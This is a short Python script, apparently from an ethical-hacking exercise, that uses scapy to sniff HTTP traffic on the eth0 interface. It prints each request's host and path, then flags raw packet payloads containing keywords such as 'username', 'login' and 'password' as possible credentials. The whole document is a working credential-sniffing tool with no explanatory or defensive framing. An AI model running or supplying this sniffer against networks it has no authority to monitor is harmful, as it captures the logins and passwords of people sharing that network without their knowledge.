#!/usr/bin/env python
import scapy.all as scapy
from scapy.layers import http
def sniff(interface):
    scapy.sniff(iface = interface , store = False , prn = process )

def geturl(packet):
    return packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path

def login_info(packet):
    if packet.haslayer(scapy.Raw):
        load = packet[scapy.Raw].load
        keywords = ["username", "user", "password", "login", "pass"]
        for keyword in keywords:
            if keyword in load:
                return load
            
def process(packet):
    if packet.haslayer(http.HTTPRequest):
        url = geturl(packet)
        print("[+] HTTP request >> "+url)
        info = login_info(packet)
        if info:
            print("\n\n[+] Possible username/password combo >> "+info+"\n\n")
sniff("eth0")
